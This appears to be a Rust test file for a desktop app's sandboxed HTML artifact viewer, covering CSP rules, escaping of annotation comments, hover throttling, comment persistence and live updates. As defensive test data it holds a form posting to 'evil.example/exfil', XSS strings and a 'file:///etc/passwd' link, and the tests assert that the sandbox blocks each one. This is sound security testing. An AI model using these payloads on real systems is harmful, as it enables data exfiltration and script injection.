mod artifact_pane;
mod project_with_chat;

use std::time::{Duration, Instant};

use artifact_pane::*;
use gpui::{
    ClipboardItem, Entity, Modifiers, MouseButton, Pixels, Point, TestAppContext,
    VisualTestContext, point, px,
};
use project_with_chat::ProjectWithChat;
use sage_core::artifacts::{ArtifactAnnotation, ArtifactKind};
use sage_domain::chat::WorkbenchWindowMode;
use sage_gpui_core::browser::viewport_hygiene::{
    HOVER_MOVE_INTERVAL_MS, HoverMoveDecision, decide_hover_move,
};
use sage_gpui_core::browser::{
    MAX_SANDBOX_MARKS, ParsedSandboxSelection, SandboxAnnotationMark, encode_sandbox_marks_json,
    parse_sandbox_selection_payload,
};
use sage_gpui_core::runtime::BackendRuntime;
use sage_gpui_core::state::WorkbenchState;
use sage_gpui_diagrams::mermaid::viewers::html::{
    EphemeralHtmlServer, inject_sandbox_csp_with_theme, validate_html_artifact,
};
use sage_workbench_store::UiTheme;

#[test]
fn an_html_artifact_gets_no_network_no_frames_and_no_local_files() {
    let page = "<html><head></head><body><iframe src='x'></iframe></body></html>";
    for source in [page, "<p>no head</p>"] {
        let page = inject_sandbox_csp_with_theme(source, true);
        for rule in [
            "default-src 'none'",
            "connect-src 'none'",
            "form-action 'none'",
            "frame-src 'none'",
        ] {
            assert!(page.contains(rule), "{rule} in {source}");
        }
        assert!(!page.to_ascii_lowercase().contains("<iframe"), "{source}");
    }
    for source in [
        "<a href='file:///etc/passwd'>x</a>",
        r"<img src='\\server\share\a.png'>",
    ] {
        assert!(validate_html_artifact(source).is_err(), "{source}");
    }
}

#[test]
fn comments_cannot_break_out_of_the_script_that_marks_them() {
    let evil = SandboxAnnotationMark {
        id: "m1".into(),
        quote: "a</script><img onerror=1>".into(),
        comment: "x&y\u{2028}z".into(),
        meta: "You".into(),
        occurrence: 1,
    };
    let encoded = encode_sandbox_marks_json(&vec![evil; MAX_SANDBOX_MARKS + 4]);
    assert!(!encoded.contains('<') && !encoded.contains('\u{2028}'));
    let marks: Vec<serde_json::Value> = serde_json::from_str(&encoded).unwrap();
    assert_eq!(marks.len(), MAX_SANDBOX_MARKS);
    assert_eq!(marks[0]["quote"], "a</script><img onerror=1>");

    let selected = r#"{"text":"One\nTwo","quote":"One Two","occurrence":2,"clicked_mark_id":"m1"}"#;
    let expected = ParsedSandboxSelection {
        text: "One\nTwo".into(),
        quote: "One Two".into(),
        occurrence: 2,
        clicked_mark_id: Some("m1".into()),
    };
    assert_eq!(parse_sandbox_selection_payload(selected), expected);
}

#[test]
fn the_mouse_reaches_only_a_page_that_is_awake() {
    let recent = Some(HOVER_MOVE_INTERVAL_MS - 1);
    for (visible, frozen, has_worker, blocked, since_last, decision) in [
        (true, false, true, false, None, HoverMoveDecision::SendNow),
        (
            true,
            false,
            true,
            false,
            recent,
            HoverMoveDecision::DeferTrailing,
        ),
        (false, false, true, false, None, HoverMoveDecision::Ignore),
        (true, true, true, false, None, HoverMoveDecision::Ignore),
        (true, false, true, true, None, HoverMoveDecision::Ignore),
    ] {
        let decided = decide_hover_move(visible, frozen, has_worker, blocked, since_last);
        assert_eq!(decided, decision, "{visible} {frozen} {blocked}");
    }
}

const PAGE: &str = "<!doctype html><style>body{margin:0;font:16px sans-serif;color:#111}\
.t{position:fixed;left:10px;margin:0;user-select:all}.b{position:fixed;height:26px}</style>\
<span style='display:none'>Target metric</span>\
<p class='t' style='top:8px'>Target metric</p><p class='t' style='top:36px'>Target metric</p>\
<h3 class='t' style='top:64px;text-transform:uppercase'>KPI Total</h3>\
<p class='t' style='top:92px'>Line one<br>Line two</p>\
<div id='late' style='position:fixed;left:10px;top:140px'></div>\
<form id='form' style='position:fixed;left:10px;top:172px;margin:0'>\
<input id='field' style='width:55px;height:24px' value='1'><button id='go' style='height:26px;width:50px'>Go</button></form>\
<button id='request' class='b' style='left:135px;top:172px;width:45px'>Req</button>\
<p id='sent' class='t' style='left:190px;top:176px'>idle</p>\
<form action='https://evil.example/exfil' method='post' style='position:fixed;left:10px;top:208px;margin:0'>\
<button style='height:26px;width:60px'>Exfil</button></form>\
<div id='hover' class='b' style='left:10px;top:244px;width:80px;background:#ccc'>Hover</div>\
<p id='hovered' class='t' style='left:100px;top:248px'>none</p>\
<button id='probe' class='b' style='left:10px;top:282px;width:60px'>Probe</button>\
<p id='probed' class='t' style='left:80px;top:286px'>none</p>\
<span id='clock' style='position:fixed;left:280px;top:8px'>0</span>\
<script>\
const $=id=>document.getElementById(id);let mode='idle',ticks=0,seen=0;\
const redraw=()=>{$('late').innerHTML=\"<p style='margin:0;user-select:all'>Late KPI</p>\"};setTimeout(redraw,120);\
setInterval(()=>{$('clock').textContent=++ticks;const tip=$('sage-mark-tooltip');\
if(tip&&tip.style.display==='block'&&tip.textContent.includes('xss-probe'))seen++},15);\
$('go').addEventListener('click',e=>{mode='button';e.stopPropagation()});\
$('field').addEventListener('keydown',e=>{if(e.key==='Enter')mode='enter'});\
$('form').addEventListener('submit',e=>{e.preventDefault();$('sent').textContent=mode;redraw()});\
$('request').addEventListener('click',()=>{mode='request';$('form').requestSubmit()});\
$('hover').addEventListener('mousemove',e=>{if(e.buttons===0)$('hovered').textContent='hovered'});\
$('probe').addEventListener('click',()=>{const css=getComputedStyle(document.documentElement);\
$('probed').textContent=[css.colorScheme,css.getPropertyValue('--sage-bg').trim(),$('xss-probe')?'bad':'clean',ticks,seen,$('sage-mark-tooltip')?.textContent].join('|')});\
</script>";

const COMMENT: &str = "rp-art-sel-comment";
const LATE_NOTE: &str = "ann-focused-card-late";
const FIRST_LINE: (f32, f32) = (35., 16.);
const SECOND_TARGET: (f32, f32) = (35., 44.);
const HEADING: (f32, f32) = (35., 72.);
const TWO_LINES: (f32, f32) = (35., 104.);
const LATE_TEXT: (f32, f32) = (35., 148.);
const SENT: (f32, f32) = (210., 184.);
const REQUEST: (f32, f32) = (155., 184.);
const EMPTY_SPOT: (f32, f32) = (350., 20.);

fn on_page(vcx: &mut VisualTestContext, (x, y): (f32, f32)) -> Point<Pixels> {
    let page = vcx.debug_bounds("browser-live-frame").unwrap();
    page.origin + point(px(x), px(y))
}

fn click_page(vcx: &mut VisualTestContext, spot: (f32, f32)) {
    if shown(vcx, COMMENT) {
        let empty = on_page(vcx, EMPTY_SPOT);
        vcx.simulate_click(empty, Modifiers::none());
        wait_for(vcx, "the menu closes", |vcx| !shown(vcx, COMMENT));
    }
    let at = on_page(vcx, spot);
    vcx.simulate_click(at, Modifiers::none());
}

fn click_page_until(vcx: &mut VisualTestContext, spot: (f32, f32), selector: &'static str) {
    click_page(vcx, spot);
    let mut clicked = Instant::now();
    wait_for(vcx, &format!("{selector} at {spot:?}"), |vcx| {
        let done = shown(vcx, selector);
        if !done && clicked.elapsed() >= Duration::from_secs(1) {
            click_page(vcx, spot);
            clicked = Instant::now();
        }
        done
    });
}

fn clipboard(vcx: &VisualTestContext) -> String {
    let copied = vcx.read_from_clipboard().and_then(|item| item.text());
    copied.unwrap_or_default()
}

fn copy_from_page(vcx: &mut VisualTestContext, spot: (f32, f32)) -> String {
    std::thread::sleep(Duration::from_millis(60));
    click_page(vcx, spot);
    settle(vcx);
    vcx.simulate_keystrokes("ctrl-c");
    settle(vcx);
    clipboard(vcx)
}

fn probe(vcx: &mut VisualTestContext) -> String {
    click_page(vcx, (35., 295.));
    copy_from_page(vcx, (110., 292.))
}

fn click_menu_copy(vcx: &mut VisualTestContext) {
    let comment = vcx.debug_bounds(COMMENT).unwrap();
    let copy = comment.right() + comment.size.width * 1.15 + px(30.);
    vcx.simulate_click(point(copy, comment.center().y), Modifiers::none());
    settle(vcx);
}

fn notes(saved: &ProjectWithChat) -> Vec<ArtifactAnnotation> {
    let (project, chat) = (&saved.project.id, &saved.chat);
    let page = saved
        .runtime
        .read_artifact_with_versions(project, chat, "page", None);
    page.unwrap().annotations
}

fn comment_on(
    vcx: &mut VisualTestContext,
    saved: &ProjectWithChat,
    spot: (f32, f32),
    text: &str,
) -> ArtifactAnnotation {
    click_page_until(vcx, spot, COMMENT);
    click(vcx, COMMENT);
    wait_for(vcx, text, |vcx| shown(vcx, "ann-comment-popover"));
    vcx.simulate_input(text);
    vcx.simulate_keystrokes("enter");
    let mut stored = None;
    wait_for(vcx, text, |_| {
        stored = notes(saved).into_iter().find(|note| note.comment == text);
        stored.is_some()
    });
    stored.unwrap()
}

fn open_page<'a>(
    cx: &'a mut TestAppContext,
    runtime: BackendRuntime,
    saved: &ProjectWithChat,
) -> (Entity<WorkbenchState>, &'a mut VisualTestContext) {
    let (state, vcx) = open_artifacts_pane(cx, runtime, saved);
    open_artifact(vcx, &state, "page");
    wait_for(vcx, "the page", |vcx| shown(vcx, "browser-live-frame"));
    (state, vcx)
}

fn leave_page(vcx: &mut VisualTestContext, state: &Entity<WorkbenchState>) {
    state.update(vcx, |state, cx| {
        state.set_window_mode(WorkbenchWindowMode::Editor, cx);
    });
    settle(vcx);
    assert_eq!(EphemeralHtmlServer::live_count(), 0);
}

static CHROMIUM_TEST_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

#[gpui::test]
fn a_live_html_artifact_works_and_keeps_its_comments_after_a_restart(cx: &mut TestAppContext) {
    let _guard = CHROMIUM_TEST_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let saved = ProjectWithChat::new();
    save_artifact(&saved, "page", ArtifactKind::Html, PAGE);
    save_note(&saved, "late", "page", "Late KPI", "Selection · v1");
    let (state, vcx) = open_page(cx, saved.runtime.clone(), &saved);

    for (theme, colors) in [
        (UiTheme::Dark, "normal|#121213|clean|"),
        (UiTheme::Light, "normal|#ffffff|clean|"),
    ] {
        state.update(vcx, |state, cx| {
            state.theme = theme;
            cx.notify();
        });
        settle(vcx);
        wait_for(vcx, colors, |vcx| probe(vcx).starts_with(colors));
    }

    wait_for(vcx, "the last mouse move arrives", |vcx| {
        for spot in [(300., 258.), (40., 258.)] {
            let at = on_page(vcx, spot);
            vcx.simulate_mouse_move(at, None, Modifiers::none());
        }
        let pause = Duration::from_millis(HOVER_MOVE_INTERVAL_MS as u64);
        vcx.executor().advance_clock(pause);
        copy_from_page(vcx, (120., 255.)) == "hovered"
    });

    for (way, spot) in [
        ("button", (90., 184.)),
        ("enter", (35., 184.)),
        ("request", REQUEST),
    ] {
        wait_for(vcx, way, |vcx| {
            click_page(vcx, spot);
            if way == "enter" {
                settle(vcx);
                vcx.simulate_keystrokes("enter");
            }
            copy_from_page(vcx, SENT) == way
        });
    }
    click_page(vcx, (35., 220.));
    std::thread::sleep(Duration::from_millis(120));
    let still_there = copy_from_page(vcx, SENT);
    assert_eq!(still_there, "request", "a form left the page");
    click_page_until(vcx, LATE_TEXT, LATE_NOTE);

    vcx.write_to_clipboard(ClipboardItem::new_string("stale".into()));
    click_page_until(vcx, TWO_LINES, COMMENT);
    click_menu_copy(vcx);
    wait_for(vcx, "Copy in the menu", |vcx| {
        !shown(vcx, COMMENT) && clipboard(vcx) == "Line one\nLine two"
    });
    click_page(vcx, TWO_LINES);
    click_page(vcx, EMPTY_SPOT);
    settle(vcx);
    wait_for(vcx, "no menu", |vcx| !shown(vcx, COMMENT));
    let until = Instant::now() + Duration::from_secs(1);
    while Instant::now() < until {
        settle(vcx);
        assert!(!shown(vcx, COMMENT), "a replaced selection came back");
        std::thread::sleep(Duration::from_millis(10));
    }
    vcx.write_to_clipboard(ClipboardItem::new_string("stale".into()));
    click_page(vcx, TWO_LINES);
    vcx.simulate_keystrokes("ctrl-c");
    wait_for(vcx, "a copy right after selecting", |vcx| {
        shown(vcx, COMMENT) && clipboard(vcx) == "Line one\nLine two"
    });

    let (inside, outside) = (on_page(vcx, FIRST_LINE), on_page(vcx, (-40., 16.)));
    vcx.simulate_mouse_down(inside, MouseButton::Left, Modifiers::none());
    settle(vcx);
    assert!(!shown(vcx, COMMENT), "a new press closes the old menu");
    vcx.simulate_mouse_move(outside, MouseButton::Left, Modifiers::none());
    vcx.simulate_mouse_up(outside, MouseButton::Left, Modifiers::none());
    wait_for(vcx, "a menu after letting go outside", |vcx| {
        shown(vcx, COMMENT)
    });
    click_menu_copy(vcx);
    wait_for(vcx, "the text pressed on", |vcx| {
        clipboard(vcx) == "Target metric"
    });
    for spot in [FIRST_LINE, HEADING, TWO_LINES] {
        let at = on_page(vcx, spot);
        vcx.simulate_click(at, Modifiers::none());
        std::thread::sleep(Duration::from_millis(20));
        settle(vcx);
    }
    wait_for(vcx, "a menu after quick clicks", |vcx| shown(vcx, COMMENT));
    click_menu_copy(vcx);
    wait_for(vcx, "the last of the quick clicks", |vcx| {
        clipboard(vcx) == "Line one\nLine two"
    });

    let mut second = None;
    for (spot, text, quote, anchor) in [
        (HEADING, "capitals", "KPI Total", "Selection · v1"),
        (TWO_LINES, "break", "Line one Line two", "Selection · v1"),
        (
            SECOND_TARGET,
            "second",
            "Target metric",
            "Selection · v1 · #2",
        ),
    ] {
        let note = comment_on(vcx, &saved, spot, text);
        assert_eq!((note.quote.as_str(), note.anchor.as_str()), (quote, anchor));
        let card: &'static str = format!("ann-focused-card-{}", note.id).leak();
        click_page_until(vcx, spot, card);
        second = Some((note.id, card));
    }
    let (second, second_card) = second.unwrap();
    let edit: &'static str = format!("rp-art-ann-edit-{second}").leak();
    state.update(vcx, |state, cx| {
        state.toasts.clear();
        cx.notify();
    });
    settle(vcx);
    click(vcx, edit);
    vcx.simulate_input(" </script><img id='xss-probe' src=x>");
    settle(vcx);
    click(vcx, "ann-edit-save");
    wait_for(vcx, "the edit is stored", |_| {
        let notes = notes(&saved);
        notes.iter().any(|note| note.comment.contains("xss-probe"))
    });
    wait_for(vcx, "the comment is plain text and stays shown", |vcx| {
        let marked = on_page(vcx, SECOND_TARGET);
        vcx.simulate_mouse_move(marked, None, Modifiers::none());
        std::thread::sleep(Duration::from_secs(1));
        let probed = probe(vcx);
        let [_, _, injected, _, seen, comment] = probed.split('|').collect::<Vec<_>>()[..] else {
            return false;
        };
        assert_eq!(injected, "clean");
        seen.parse::<u32>().unwrap_or(0) >= 5 && comment.contains("xss-probe")
    });
    click_page(vcx, REQUEST);
    std::thread::sleep(Duration::from_millis(140));
    click_page_until(vcx, LATE_TEXT, LATE_NOTE);
    leave_page(vcx, &state);

    let restarted = BackendRuntime::open_in(saved.folder.join("profile")).unwrap();
    let (state, vcx) = open_page(cx, restarted, &saved);
    click_page_until(vcx, LATE_TEXT, LATE_NOTE);
    click_page_until(vcx, SECOND_TARGET, second_card);
    let edit = vcx.debug_bounds(edit).unwrap();
    let resolve = point(edit.left() - px(30.), edit.center().y);
    vcx.simulate_click(resolve, Modifiers::none());
    wait_for(vcx, "the comment is resolved", |_| {
        let notes = notes(&saved);
        notes.iter().any(|note| note.id == second && note.resolved)
    });
    click_page_until(vcx, SECOND_TARGET, COMMENT);
    leave_page(vcx, &state);
    wait_until_chromium_is_gone(vcx);
}

#[gpui::test]
fn scrolled_html_pin_keeps_offset_and_independent_boxes(cx: &mut TestAppContext) {
    let _guard = CHROMIUM_TEST_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    let saved = ProjectWithChat::new();
    let tall = "<!doctype html><style>body{margin:0;height:2400px;background:#fff;color:#111}</style>\
<div style='padding:20px'>Tall page</div>";
    save_artifact(&saved, "page", ArtifactKind::Html, tall);
    let (state, vcx) = open_page(cx, saved.runtime.clone(), &saved);
    let center = on_page(vcx, (180., 160.));
    for _ in 0..4 {
        vcx.simulate_event(gpui::ScrollEvent {
            position: center,
            delta: gpui::ScrollDelta::Pixels(point(px(0.), px(-240.))),
            ..Default::default()
        });
        std::thread::sleep(Duration::from_millis(80));
        settle(vcx);
    }
    let pin_at = |vcx: &mut VisualTestContext, spot: (f32, f32), text: &str| {
        click(vcx, "rp-art-spatial-toggle");
        wait_for(vcx, "pin capture layer", |vcx| {
            shown(vcx, "rp-art-spatial-capture")
        });
        let at = on_page(vcx, spot);
        vcx.simulate_click(at, Modifiers::none());
        wait_for(vcx, "pin comment popover", |vcx| {
            shown(vcx, "ann-comment-popover")
        });
        vcx.simulate_input(text);
    };
    pin_at(vcx, (100., 120.), "first pin draft");
    vcx.simulate_keystrokes("enter");
    let mut first = None;
    wait_for(vcx, "first pin saved", |_| {
        first = notes(&saved)
            .into_iter()
            .find(|n| n.comment == "first pin draft");
        first.is_some()
    });
    pin_at(vcx, (220., 220.), "second pin");
    vcx.simulate_keystrokes("enter");
    let mut stored = None;
    wait_for(vcx, "second pin saved", |_| {
        stored = notes(&saved)
            .into_iter()
            .find(|n| n.comment == "second pin");
        stored.is_some()
    });
    let parse_y = |anchor: &str| -> f32 {
        anchor
            .split("y=")
            .nth(1)
            .and_then(|s| s.strip_suffix("px"))
            .and_then(|s| s.parse().ok())
            .unwrap_or(0.0)
    };
    let (y1, y2) = (
        parse_y(&first.as_ref().unwrap().anchor),
        parse_y(&stored.as_ref().unwrap().anchor),
    );
    assert!(
        y1 > 260.0 && y2 > y1 + 80.0,
        "expected scrolled distinct pins: y1={y1}, y2={y2}"
    );
    leave_page(vcx, &state);
    wait_until_chromium_is_gone(vcx);
}

#[gpui::test]
fn live_html_revision_updates_in_place_across_streaming_write(cx: &mut TestAppContext) {
    let _guard = CHROMIUM_TEST_LOCK.lock().unwrap_or_else(|e| e.into_inner());
    use sage_acp_core::UnsavedArtifact;
    use sage_acp_service::{ArtifactChange, ArtifactsNotice};
    use sage_gpui_core::runtime::BackendEvent;
    let saved = ProjectWithChat::new();
    let v1 = "<!doctype html><style>body{margin:0;color:#111}</style><p id='v' style='user-select:all'>ver-one</p>";
    let v2 = "<!doctype html><style>body{margin:0;color:#111}</style><p id='v' style='user-select:all'>ver-two</p>";
    save_artifact(&saved, "page", ArtifactKind::Html, v1);
    let (state, vcx) = open_page(cx, saved.runtime.clone(), &saved);
    let monitor = sage_resource_monitor::ResourceMonitor::new();
    let pids = || -> std::collections::BTreeSet<u32> {
        monitor
            .sample()
            .processes
            .into_iter()
            .filter(|p| p.pid != std::process::id() && !p.command.contains("--type="))
            .map(|p| p.pid)
            .collect()
    };
    let pids_before = pids();
    assert!(!pids_before.is_empty());
    let servers_before = EphemeralHtmlServer::live_count();

    let writing = BackendEvent::ArtifactsNotice(ArtifactsNotice {
        project_id: saved.project.id.clone(),
        chat_id: saved.chat.clone(),
        change: ArtifactChange::Writing(UnsavedArtifact {
            tool_call_id: "call-v2".into(),
            artifact_id: Some("page".into()),
            title: Some("page".into()),
            kind: Some(ArtifactKind::Html),
            language: None,
            content: "<!doctype html><p>streaming-incomplete".into(),
            open: true,
            is_patch: false,
        }),
    });
    state.update(vcx, |s, cx| s.handle_backend_events(vec![writing], cx));
    settle(vcx);
    assert!(!shown(vcx, "rp-artifact-writing"));
    assert!(shown(vcx, "browser-live-frame"));
    assert_eq!(EphemeralHtmlServer::live_count(), servers_before);

    click(vcx, "rp-art-spatial-toggle");
    wait_for(vcx, "pin capture layer during write", |vcx| {
        shown(vcx, "rp-art-spatial-capture")
    });
    let at = on_page(vcx, (100., 80.));
    vcx.simulate_click(at, Modifiers::none());
    wait_for(vcx, "pin comment popover during write", |vcx| {
        shown(vcx, "ann-comment-popover")
    });
    vcx.simulate_input("pin during write");
    vcx.simulate_keystrokes("enter");
    wait_for(vcx, "v1 pin stored during v2 write", |_| {
        notes(&saved)
            .iter()
            .any(|n| n.comment == "pin during write" && n.version == 1)
    });

    save_artifact_at(&saved, "page", ArtifactKind::Html, v2, 2000);
    let finished = BackendEvent::ArtifactsNotice(ArtifactsNotice {
        project_id: saved.project.id.clone(),
        chat_id: saved.chat.clone(),
        change: ArtifactChange::Saved {
            artifact_id: "page".into(),
            version: 2,
        },
    });
    let changed = BackendEvent::ArtifactsChanged {
        project_id: saved.project.id.clone(),
        chat_id: saved.chat.clone(),
        artifact_id: Some("page".into()),
    };
    state.update(vcx, |s, cx| {
        s.handle_backend_events(vec![changed, finished], cx)
    });
    wait_for(vcx, "v2 hot-swapped", |vcx| {
        copy_from_page(vcx, (30., 16.)) == "ver-two"
    });
    assert_eq!(EphemeralHtmlServer::live_count(), servers_before);
    assert_eq!(pids(), pids_before, "Chromium worker must stay the same");
    leave_page(vcx, &state);
    wait_until_chromium_is_gone(vcx);
}
